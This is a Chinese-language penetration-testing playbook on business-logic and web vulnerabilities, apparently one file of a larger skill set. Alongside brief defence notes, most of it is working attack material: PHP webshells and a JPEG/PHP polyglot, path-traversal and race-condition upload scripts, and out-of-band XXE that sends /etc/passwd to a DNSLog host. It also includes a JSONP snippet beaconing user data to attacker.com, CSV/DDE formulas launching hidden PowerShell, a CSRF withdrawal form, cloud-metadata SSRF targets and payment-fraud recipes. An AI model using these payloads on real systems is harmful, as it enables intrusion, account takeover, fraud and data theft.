# 业务逻辑漏洞 — 扩展场景

> 配套 [SKILL.md](./SKILL.md)、[METHODOLOGY.md](./METHODOLOGY.md)、[CHECKLIST.md](./CHECKLIST.md)。含支付、验证码、密码重置、用户枚举、越权场景及授课实战案例（§10–§13）。

## 1. 支付精度与溢出攻击

### 整数溢出
```
# int32 最大值 2,147,483,647；C/Java: int amount = price * quantity;
quantity: 2147483648 → 溢出为负数 → 入账而非扣款
# 两正数相乘回绕为负数
```

### 小数精度利用
```
quantity: 0.001  → 扣款 ¥0.01（向下取整）但仍收到 1 件
# 部分退款：订单 3×¥100=¥300，退款 2.9 件 → 退 ¥290 保留全部 3 件
```

### 负值攻击
```
{"item": "laptop", "quantity": -1, "price": 999}  → 合计 -¥999 → 入账
{"shipping_method": "express", "shipping_fee": -50} → 降低总额
{"discount_amount": -100} → 变成加 ¥100 而非减
```

### 支付参数篡改
```
price / amount / total         → 0.01
discount_code / coupon_id      → 复用 / 叠加
currency / currency_code       → 更弱势币种
payment_method / gateway       → test/sandbox 网关
installments / period          → 0 或负数
account_id / receiver          → 攻击者账户
return_url / notify_url        → 攻击者服务器（捕获确认）
```

## 2. 条件竞争 — 实用模式

### 单订单单优惠券绕过
```bash
for i in $(seq 1 20); do
  curl -s -X POST https://target.com/api/apply-coupon \
    -H "Cookie: session=..." -d "coupon=SAVE50&order_id=12345" &
done
wait
# 检查与扣减非原子 → 多次申请成功
```

### 礼品卡重复消费
```
Burp Repeater 复制兑换请求 10 份，"Send group in parallel"；竞争窗口：余额检查→扣减。
```

## 3. 验证码绕过技术

### 丢弃校验请求
```
正常：/api/captcha 取图 → 输入 → 提交
绕过：Burp DROP 发往 /api/captcha 的请求 → 服务端验证码不变 → 复用同一值
```

### 移除验证码参数
```
校验逻辑为"verifycode 存在才校验"时删除该参数：
之前：username=admin&password=test&verifycode=abc123
之后：username=admin&password=test → 走无验证码旧路径
```

### 重置验证码失败计数器
```
在 session/cookie 中记录失败次数 → 每次尝试间清 cookie 或新建会话归零
```

### 基于 OCR 的验证码破解
```python
from PIL import Image
import pytesseract
# pip install pytesseract Pillow; brew install tesseract
img = Image.open("captcha.png")
text = pytesseract.image_to_string(img)
print(f"Captcha: {text.strip()}")
# 灰度化、二值化、去噪可提升准确率
```

## 4. 任意密码重置漏洞

### 可预测的重置令牌
```
token = md5(username)           → 可为任意用户计算
token = md5(email + timestamp)  → 缩小暴力破解窗口
token = base64(user_id)         → 可还原
token = sequential_number       → 可枚举
token = username + 4_digit_rand → 爆破 0000-9999
```

### 会话替换攻击
```
1 为自己邮箱申请重置收链接 → 2 点击进入"输入新密码" → 3 同会话把 username/email 改为受害者 → 4 提交
若会话只记"正在重置"而不记"为哪个用户" → 重置受害者密码
```

### 注册覆盖
```
若用户名唯一但注册未检查已存在：用受害者用户名注册 → 覆盖/合并旧账户 → 用新密码登录
```

## 5. 用户信息枚举

### 登录错误消息差异
```
admin    → "Incorrect password"（用户存在）
nonexist → "User not found"（不存在）
安全做法：均返回 "Invalid username or password"
```

### 掩码数据重构
```
端点 A：138****5678 / 端点 B：1384***5678 / 端点 C：13845**678 → 组合重构 13845675678
```

### 基于 Cookie 的授权绕过
```
Cookie: uid=dXNlcjE= ("user1") → 改为 uid=YWRtaW4x ("admin1") → 信任则垂直越权
```

## 6. 功能限制绕过

### 数组参数叠加多张优惠券
```
couponid[0]=SAVE20&couponid[1]=SAVE30
或 {"coupon_ids": ["SAVE20", "SAVE30", "WELCOME10"]} → 后端遍历叠加突破上限
```

### 仅前端限制
```
<input type="text" disabled="disabled" readonly="readonly" value="110010">
移除 disabled/readonly，或 Burp 改响应移除，或直接构造 POST
```

## 7. 通过业务逻辑实施拒绝服务

### 应用层 DoS（非 DDoS）
```
CVE-2015-4024：PHP multipart/form-data 边界 → 正则回溯
CVE-2020-13935：Tomcat WebSocket 帧 → 无限循环
CVE-2013-2028：Nginx chunked transfer 负长度 → 缓冲区溢出
python3 tcdos.py -u ws://target/endpoint -t 10
```

## 8. 支付操纵矩阵

| # | 攻击 | 方法 |
|---|---|---|
| 1 | 价格参数篡改 | `amount=100`→`amount=1` |
| 2 | 负数数量/金额 | `quantity=-1`/`amount=-100` 造成退款入账 |
| 3 | 币种混淆 | `currency=USD`→`currency=IDR` |
| 4 | 回调通知伪造 | 伪造网关回调标记已支付 |
| 5 | 支付条件竞争 | 同购物车并发结算 |
| 6 | 优惠券叠加 | 复用同券或组合不可叠加券 |
| 7 | 不退货退款 | 退款跳过退货 |
| 8 | 支付状态操纵 | API 改 pending→paid |
| 9 | 拆单绕过 | 拆成低于阈值小额 |
| 10 | MongoDB 操作符注入 | `{"price": {"$gt": 0}}` |

测试方法论：
```
1 梳理完整流程（购物车→结算→支付→回调→确认）
2 每步测：参数篡改、跳过、重放、条件竞争
3 检查价格服务端重算还是信任客户端
4 回调端点：校验签名？来源 IP？幂等性？
5 单独测退款流程（反向流程同样漏洞）
```

## 9. 状态机绕过方法论

| 攻击 | 手法 |
|---|---|
| 前端步骤跳过 | 直接访问 `/step3` |
| 响应篡改 | `{"step":"1","allowed":"false"}` → `{"step":"3","allowed":"true"}` |
| 直接改状态 | `PUT /order/123 {"status":"completed"}` |
| 重放上一步 | 完成第 2 步后重放改过数据的第 1 步 |
| 会话交换 | 用户 A 开始，用户 B 完成 |

校验绕过：步骤 1 请求验证码→2 输入校验→3 设新密码。攻击：跳过步骤 2 —— 直接 POST /reset-password、响应 fail→success、DOM 移除 disabled、改 cookie/session 标记"步骤 2 已完成"。

## 10. 隐私合规与实名认证场景

### 10.1 实名"重放以重置"循环
```
1 POST /auth/realname {"realName":"测试","cardNumber":"...6012","frontImage":"<base64>","backImage":"<base64>"}  ← cardNumber 故意写错
2 响应 {"msg":"success","code":200,"data":null,"ok":true}  ← 存为"已提交/审核中"但业务视为"被驳回"
3 UI 出现编辑按钮 → 用目标身份再次提交 → 实名绑定被切换，不触发永久锁定
```
判据：控制器每次 POST 都写"已提交"，驳回分支只重置"可编辑"标志。防御：驳回须人工复核或锁定 ≥24h。合规：防沉迷规避、账号转卖、KYC 洗白。

### 10.2 侧信道枚举身份证 / 手机号
```
Burp Intruder 递增 idCard 后缀，状态码恒 200 但 Length 不同：
  Length: 531 ← 首个有效组合；501 ← 无效
  body code:200→绑定有效 / 501→卡号错误 / 531→姓名卡号不匹配但卡号存在
Comment 列 "Contains a JWT" → 校验成功时响应泄漏 token
```
防御：失败路径统一响应（同状态码/Length/body），每 IP/deviceId 限流。

### 10.3 掩码字段跨端点重构
```
/api/profile/me     → 138****5678
/api/order/list     → 1384***5678
/api/coupon/list    → 13845**678
/api/notice/preview → 138456*5678
```
组合掩码位还原 `13845675678`；邮箱同理（`a****@gmail.com`、`ab***@gmail.com`）。防御：统一掩码规则 + 单元测试逐字节一致。

### 10.4 通用响应敏感字段泄漏
```http
GET /api/user/profile
{"id":31,"username":"alice","password":"$2a$10$...","id_card":"320...8412","phone":"13888888888","real_name":"...","address":"..."}
```
```
搜响应键：password / passwd / salt / id_card / idcard / 身份证 / cardNumber / bankCard / email / phone / mobile → 任一命中即 P1
```
合规：网安法 §38、GDPR Art. 5(1)(c) 数据最小化。

## 11. 支付逻辑漏洞实战场景

### 11.1 删除 `prizeIdList` 实现 0 元购 — 活动报名
目标：Keep "命中注定 520" 线上跑（付费奖牌）。
```http
POST /activity/register {"activityId":"...","prizeIdList":["6264e6948fe587000113e2d9"],"userId":"..."}
→ {"ok":true,"payType":"paid","amount":38}
# 删除 prizeIdList
POST /activity/register {"activityId":"...","userId":"..."}
→ {"ok":true,"payType":"free"}   ← 0 元报名成功仍生效
```
复现：Burp 删整个 `prizeIdList` 键转发。判据：服务端把"未列付费奖牌"当"无需支付"但库仍分配名额。

### 11.2 小数数量实现 0 元购 — 购物车
```http
PUT /cart/update {"id":114016,"skuQty":0.02}   # ¥500→¥10，发货 1 台
POST /order/place {"items":[{"FoodNum":0.01,"foodId":88}]}  # 长鱼汤 ¥68→¥0.68，orderId 2206100122496404, payStatus:1
```
防御：`quantity ∈ ℤ ∧ quantity ≥ 1`；用整数分与整数件数。

### 11.3 小数精度实现半价充值
```http
POST /wallet/recharge {"amount":0.019}
# 网关扣 ¥0.01（下取整），钱包入 ¥0.02（上取整），每轮净赚 ¥0.01
```
防御：全链路整数分。

### 11.4 负优惠券 / 负数量 — 反向扣款
```http
POST /checkout
{"price":99,"couponAmount":-100}     → 最终 99+100=199 ❌
{"itemId":"x","quantity":-5,"price":100} → 合计 -500 → 银行入账
```
逐字段替换 `-1`、`0`、`99999999`、`0.01`、`-99.99`；注意 pgsql/mysql/应用层差异。

### 11.5 状态字段伪造 — 跳过真实支付
```http
POST /order/submit {"cart_id":"1234","payment_status":"paid","is_paid":1}
→ {"orderStatus":"success"}
# 客户端信任响应字段：
{"error_msg":"旧密码错误","error_code":99999,"success":false} → Burp 改 → {"success":true,"error_code":1}
# 前端 if (response.success) { goNextStep(); } 继续执行
```
常见于改密码/换手机/提现。

### 11.6 优惠券 / 可选货币字段 — 叠加与覆盖
```
price | amount | total | total_amount | total_price → 0.01, -100, 999999999
discount_code | coupon_id | coupon_amount → 复用、叠加、负数
currency | currency_code | currency_unit → USD ↔ IDR ↔ VND
payment_method | gateway | channel → 无效名、sandbox 名
installments | period → 0, -1, 99
account_id | receiver | username | uid → 攻击者/受害者
return_url | notify_url | callback_url → 攻击者服务器
```

### 11.7 多设备并发订阅折扣
详见 [SKILL.md §2 多设备并发 VIP 订阅](./SKILL.md)：
```
3 台设备登录同账户走到支付面板 → 设备1支付 +1 月优惠价 → 30s 内设备2 +1 月 → 设备3 重复
→ 一次折扣 = N 个月 VIP；同手法适用于"补差价升级会员"
```

## 12. 注册与验证码实战场景

### 12.1 验证码未绑定手机号 — 注册劫持
```
正常：输入 13888888887 → 收 1468 → POST /register {"phone":"13888888887","code":"1468","username":"self"}
绕过：把码发到自己手机收 1468 → 改 POST {"phone":"VICTIM_PHONE","code":"1468","username":"self"}
→ 注册绑定受害者手机的新账号 → 受害者被顶下线/冒用
```
防御：(phone, code) 原子配对。

### 12.2 短信轰炸 — 六种绕过
基础 `POST /sendCode {"phone":"..."}` 被限流时：
```
1 并发：Turbo Intruder concurrentConnections=30
2 COOKIE：删 JSESSIONID → 计数器归零
3 空白/编码："13888888888 " / "+8613888888888" / "008613888888888" / "13888888888\r\n" / "13888888888,13888888888"（拆分发送两次）
4 长度溢出："138888888889" 网关截断前 11 位，计数看到"另一个"号码
5 参数污染：?phone=A&phone=A（或 phone=[A,A]）
6 多接口：/api/sendCode 与 /api/v2/sendCode 计数器不共享
```
防御：限流判断前先 trim+规范化，维度覆盖规范化手机号+IP+deviceId。

### 12.3 验证码在响应中回显
```http
GET /tcode.html?phoneNumber=18888888887
HTTP/1.1 200 OK
{"msg":"操作成功","randm":9759,"code":0}
```
```
grep '"randm"\|"verify_code"\|"captcha"\|"sms_code"' all-responses.log → 下发验证码出现在 JSON 即 P0
```

### 12.4 前端表单绕过 — 直接调用后端
```
前端：image_captcha+sms_code+phone+password，JS 拒空
后端 /api/register 只校验 sms_code+phone → 不带 image_captcha 直接调用被接受
（某些系统缺 sms_code 只要参数键不存在也接受）
```

### 12.5 密码字段 XSS（存储型）
```html
<img src=x onerror=alert(document.cookie)>
```
验证个人主页/评论区/后台用户列表（后台 XSS = 完全接管）是否触发。

## 13. 找回密码实战场景

### 13.1 Windows PHP 的 `auth = md5(rand())` — 完全可枚举
```php
$auth = md5(rand());  // Windows RAND_MAX=32768
$link = "/resetpassword.php?id=$auth";
mail($user, "click: $link");
```
字典：
```php
<?php
$dict = [];
for ($i = 0; $i <= 32768; $i++) { $dict[] = md5($i); }
file_put_contents('auth_dict.txt', implode("\n", $dict));
```
对 `/resetpassword.php?id=§MD5§` 跑 Intruder，命中跳"设置新密码"。变体：PHP<7.1 `mt_rand()` 未调 `mt_srand()`；Node `Math.random()`（Xorshift128+，约 5 输出可逆，`v8-randomness-predictor`）；C# `new Random()` 种子=`Environment.TickCount`。

### 13.2 会话替换式密码重置
```
1 为 ATTACKER@example.com 申请重置收 token 邮件
2 打开链接进"输入新密码"（会话记"重置进行中"）
3 拦截 POST /reset/setpwd {"email":"ATTACKER@example.com","newPwd":"P@ssw0rd!"} → 改为 {"email":"VICTIM@example.com","newPwd":"P@ssw0rd!"}
4 服务端检查"有进行中重置"→ 应用到 body 中任意 email → 受害者密码变 P@ssw0rd!
```
判据：会话记"重置进行中"但未绑定最初校验的 email。防御：会话条目绑定具体用户/邮箱，不匹配直接失败关闭。

### 13.3 校验步骤中的重置码替换
```
1 输入 "victim" → 提示验证码已发 → 2 输入 "111111"（错）→ 失败
3 Burp 改失败响应 → {"success":true,"step":3}
4 前端跳"设新密码" → 5 提交（服务端未重校步骤2）→ 受害者密码被重置
```
与 §11.5 同套响应篡改模式。

### 13.4 重置令牌未绑定账户
```
1 账户 A 申请重置得 T_A → 2 账户 B 得 T_B → 3 用 T_A 指定受害者：/reset/confirm?token=T_A&user=victim
4 服务端："T_A 有效，为 body 指定用户确认" → 重置受害者
```
防御：签发时持久化 `(token, user_id, expiry, used_flag)` 并逐步校验绑定。

### 13.5 改邮箱 → 重置令牌重放
```
1 账户 A 申请重置得 T → 2 改邮箱 A@...→A2@... → 3 POST /reset/confirm {"token":"T","newPwd":"..."}
若 token 绑邮箱字符串却不校验"当前用户当前邮箱" → 重放有效，账户劫持
```
防御：token 绑定不可变 user_id。

### 13.6 注册绕过邮箱验证
```
用 VICTIM@example.com 注册（未验证）→ 若系统立即建账户且后续验证"合并"，可预注册所有目标用户名/邮箱等待
→ 受害者用同邮箱注册被视为"重复注册"并转发认证状态到已有记录 → 接管
```

### 13.7 移动端场景的跳转劫持
```text
GET /reset/done?next=/login
GET /reset/done?next=https://attacker.com/login   ← 不校验则 SSRF/钓鱼
GET /reset/done?next=//attacker.com               ← 协议相对
GET /reset/done?next=/login@attacker.com          ← user-info 技巧
GET /reset/done?next=javascript:alert(1)          ← <a href> 中 XSS
```
完整清单见 [CHECKLIST.md §11](./CHECKLIST.md)。

## 14. IDOR / 授权 — 可复现演练

> 配套 [SKILL.md §11.6](./SKILL.md)、[CHECKLIST.md §8](./CHECKLIST.md)。每个演练 30 秒可复现：抓包、替换字段、重放。

### 14.1 水平 IDOR — 单字段替换
```bash
SESSION_A="<your own cookie>"
A_RESOURCE_ID=10001
B_RESOURCE_ID=10002
curl -s -H "Cookie: $SESSION_A" "https://target/api/orders/$A_RESOURCE_ID" -o /tmp/a.json
curl -s -H "Cookie: $SESSION_A" "https://target/api/orders/$B_RESOURCE_ID" -o /tmp/b.json
diff /tmp/a.json /tmp/b.json
```
b.json 返真实他人订单即 IDOR。用 `seq 10000 10100` 枚举但**确认前三处命中即停并上报**。

### 14.2 垂直 IDOR — 请求体切角色
```http
POST /api/user/profile/update HTTP/1.1
Host: target.com
Cookie: session=NORMAL_USER
Content-Type: application/json

{"uid":10001,"nickname":"test","role":"admin","is_admin":true,"level":99,"department_id":1}
```
同 cookie 调 `/api/admin/users` 等管理端点，200 带敏感数据即服务端信任 role 字段/会话缓存。

### 14.3 UID 与 Token 不匹配
```python
import requests
S_A = requests.Session()
S_A.cookies.set("token", "TOKEN_A_VALID")
for victim_uid in range(10000, 10010):
    r = S_A.get(f"https://target/api/account/info", params={"uid": victim_uid})
    print(victim_uid, r.status_code, r.text[:200])
```
Token 是 A、uid 是 B，响应随 uid 变化即水平 IDOR（电商/金融科技高频高危）。

### 14.4 无旧凭据校验的重新绑定
```http
POST /api/user/bind/email HTTP/1.1
Cookie: session=VICTIM_SESSION
Content-Type: application/json

{"new_email":"attacker@evil.com","verify_code":"ANY"}
```
一次确认三类：无旧邮箱确认绑定新邮箱（接管）、接受任意 verify_code、缺验证码字段。三者任一即账户接管。

### 14.5 多渠道一致性扫描
```bash
curl -X POST https://web.target.com/api/v1/order/cancel/123 ...
curl -X POST https://m.target.com/h5/order/cancel -d "id=123" ...
curl -X POST https://api.target.com/mobile/order/cancel -H "User-Agent: TargetApp/3.5.0 (Android)" -d "id=123" ...
curl -X POST https://target.com/admin/order/cancel -d "order_id=123" ...
```
Web 封了移动端可能开着；四端点由四团队四年分写，鉴权难对齐，务必四个都测。

## 15. 文件上传 — 载荷库与复现窗口

> 配套 [SKILL.md §11.8](./SKILL.md)、[CHECKLIST.md §16](./CHECKLIST.md)。

### 15.1 扩展名绕过实验清单（八个都跑，从粗到严）
```
shell.php                    ← 无黑名单
shell.php5 / .phtml / .pht   ← Apache 少见扩展
shell.PhP / .pHP             ← 大小写混写
shell.php.jpg                ← 双扩展取第一个
shell.php;.jpg               ← Apache ; 分割
shell.php%00.jpg             ← 空字节
shell.php.                   ← 尾部点号（IIS）
shell.php/                   ← 尾部斜杠
```
JSP/ASP/WAR：`shell.jsp / .jspx / .jsw / .jsv / .jspf`、`shell.aspx / .asp / .asa / .cer / .cdx / .htr`、`exploit.war`（Tomcat manager 部署）。

### 15.2 多语言聚合上传 — 既是图片也是 shell
```bash
printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00' > poly.jpg
echo '<?php @eval($_REQUEST[0]); ?>' >> poly.jpg
# 以 shell.jpg 上传头像 → 触发：AddHandler application/x-httpd-php .jpg 或 LFI ?file=/uploads/123/shell.jpg
```
`file poly.jpg` 验证仍识别为 JPG（过 MIME 嗅探）。

### 15.3 Office（docx/xlsx）重打包注入 XXE / DDE
```bash
mkdir doc-payload && cd doc-payload
unzip ../template.docx
sed -i 's#<w:body>#<w:body><!DOCTYPE foo [<!ENTITY x SYSTEM "http://evil/dtd">]>\&x;#' word/document.xml
zip -r ../malicious.docx .
cd ..
```
DDE（老版 Office 打开 Excel 即执行）：
```
=cmd|'/c calc.exe'!A1
=cmd|'/c powershell -nop -w hidden -c "..."'!A1
```

### 15.4 文件名路径穿越
```http
POST /api/upload HTTP/1.1
Content-Type: multipart/form-data; boundary=---x

---x
Content-Disposition: form-data; name="file"; filename="../../../../var/www/html/shell.php"
Content-Type: application/octet-stream

<?php system($_GET['c']); ?>
---x--
```
未净化传入 `os.path.join(base, filename)` → 落到穿越路径 → `https://target/shell.php?c=id` 确认。

### 15.5 竞争窗口利用 — AV 清理前可用期
```python
import requests, threading, time
UPLOAD = "https://target/api/upload"
ACCESS = "https://target/uploads/{}/shell.php"
def upload(i):
    files = {"file": ("shell.php", "<?php system($_GET[0]); ?>", "image/jpeg")}
    r = requests.post(UPLOAD, files=files, cookies={"session": "..."})
    return r.json().get("path")
def hammer_access(path):
    deadline = time.time() + 10
    while time.time() < deadline:
        r = requests.get(ACCESS.format(path), params={"0": "id"})
        if "uid=" in r.text:
            print("HIT", path); break
paths = [upload(i) for i in range(20)]
for p in paths:
    threading.Thread(target=hammer_access, args=(p,)).start()
```
上传后到 AV 扫描间 10 秒窗口即命中区间。

### 15.6 ZIP 炸弹（谨慎）
```bash
# 42.zip（10MB → 解压 4.5PB）
curl -O https://www.bamsoftware.com/hacks/zipbomb/42.zip
# 上传"导入时解压"端点 → CPU 飙升/OOM 即无上限约束
```
防御：限制单文件解压后大小 + 总大小。

### 15.7 CSV / XLSX 公式注入
```csv
name,email
=cmd|'/c calc'!A1,attacker@example.com
=HYPERLINK("http://evil/?u="&A2&A3,"click here"),admin@target.com
@SUM(1+1)*cmd|'/c calc'!A1,test@example.com
+1+cmd|'/c calc'!A1,test2@example.com
-1+cmd|'/c calc'!A1,test3@example.com
```
防御：`=`、`+`、`-`、`@` 开头加单引号前缀，或用 `quoting=csv.QUOTE_ALL`。

## 16. SSRF / XXE / 带外 — 可直接上场的载荷

> 配套 [SKILL.md §11.9](./SKILL.md)、[CHECKLIST.md §17](./CHECKLIST.md)。

### 16.1 带外（OOB）搭建
```bash
# DNSLog：https://dnslog.cn 注册域名，<random>.<your>.dnslog.cn 请求被记录
# Burp Collaborator：Burp 菜单 → Collaborator client → Copy to clipboard
python3 -m http.server 8080      # stdout 显示请求
ncat -lv -p 8080 -k -c 'cat'     # 带 body 记录
```
载荷中用得到的域名（如 `xy12.YOUR.dnslog.cn`）。

### 16.2 XXE — 直接读取
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY x SYSTEM "file:///etc/passwd"> ]>
<root><name>&x;</name></root>
```
以 `Content-Type: application/xml` 发往 XML 解析端点（SOAP/OPDS/RSS/OOXML/SVG）。

### 16.3 XXE — 盲注带外回传
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd  SYSTEM "http://YOUR.dnslog.cn/x.dtd">
  %dtd; %send;
]>
<root></root>
```
托管 `x.dtd`：
```xml
<!ENTITY % all "<!ENTITY % send SYSTEM 'http://YOUR.dnslog.cn/?d=%file;'>">
%all;
```
DNSLog 观察文件内容作为子域/查询参数带出（长文件 URL 编码会失败，完整读取用 PortSwigger Academy 参数实体技巧）。

### 16.4 SSRF — 云元数据扫描
```
http://169.254.169.254/latest/meta-data/                  # AWS
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
http://metadata.google.internal/computeMetadata/v1/    + Header: Metadata-Flavor: Google
http://100.100.100.200/latest/meta-data/                  # Aliyun
http://169.254.169.254/metadata/instance?api-version=2021-02-01  + Header: Metadata: true (Azure)
```
任一回显 → **立即上报**（云凭据泄漏是最大影响 SSRF）。

### 16.5 SSRF — 内网资产发现
```
http://127.0.0.1:6379/                  # Redis
http://127.0.0.1:11211/stats            # Memcached（试 gopher）
http://127.0.0.1:8500/v1/agent/self     # Consul
http://127.0.0.1:2379/v2/keys           # etcd
http://127.0.0.1:9200/_cat/indices?v    # Elasticsearch
http://127.0.0.1:5432/                  # PostgreSQL banner
http://10.0.0.0/8 ranges                # 内部 API
gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aping%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$ ...
```
用 `gopherus` 生成（https://github.com/tarunkant/Gopherus）写 crontab 实现 RCE。

### 16.6 SSRF — DNS 重绑定绕过
服务端先解析校验、稍后重新解析时：域名指向 TTL=0 记录在 `1.2.3.4`（过校验）与 `127.0.0.1`（目标）间切换。
工具：`python3 -m http.server` + `socat` DNS、https://lock.cmpxchg8b.com/rebinder.html、whonow（https://github.com/brannondorsey/whonow）。

### 16.7 CSRF — 自动提交表单
```html
<!DOCTYPE html><html><body>
<form id=f action="https://target/api/withdraw" method="POST" enctype="application/x-www-form-urlencoded">
  <input name="amount" value="999999">
  <input name="to_account" value="attacker_account">
</form>
<script>document.getElementById('f').submit();</script>
</body></html>
```
受害者登录访问即带 cookie 发出。防御：SameSite=Lax/Strict + Anti-CSRF token + Origin/Referer。

### 16.8 JSONP 作为读取原语
```html
<script src="https://target.com/api/user/profile?callback=stealUserProfile"></script>
<script>
function stealUserProfile(data) { navigator.sendBeacon("https://attacker.com/log", JSON.stringify(data)); }
</script>
```
敏感数据 + 任意 callback 不校验来源 → 访问 attacker.com 者泄漏资料。防御：不通过 JSONP 返敏感数据，callback 白名单 + 校验 Origin/Referer。

## 17. 复现窗口 — 各类漏洞何时可达

| 漏洞类型 | 最佳测试窗口 | 原因 |
|---|---|---|
| 支付/优惠券条件竞争 | 03:00–05:00 | 流量低，争用小，窗口变宽 |
| 价格×数量整数溢出 | 发版后（得发布说明） | 新 SKU/流程常漏上界校验 |
| 验证码限流 | 任意，突发 ≤30s | 限流器多用 60s 滑动窗口 |
| 全新 IDOR | 上线后最初 24h | RBAC 很少及时审计新端点 |
| 文件上传竞争 | 低谷期 AV 扫描窗口刚结束 | 扫描器加载未运行，文件停留久 |
| 云资产上的 SSRF | 任意 | 元数据端点从不休眠 |

变更管控窗口（银行/电信）目标：记录 JS bundle `Last-Modified`，每次发布 48h 后复测。
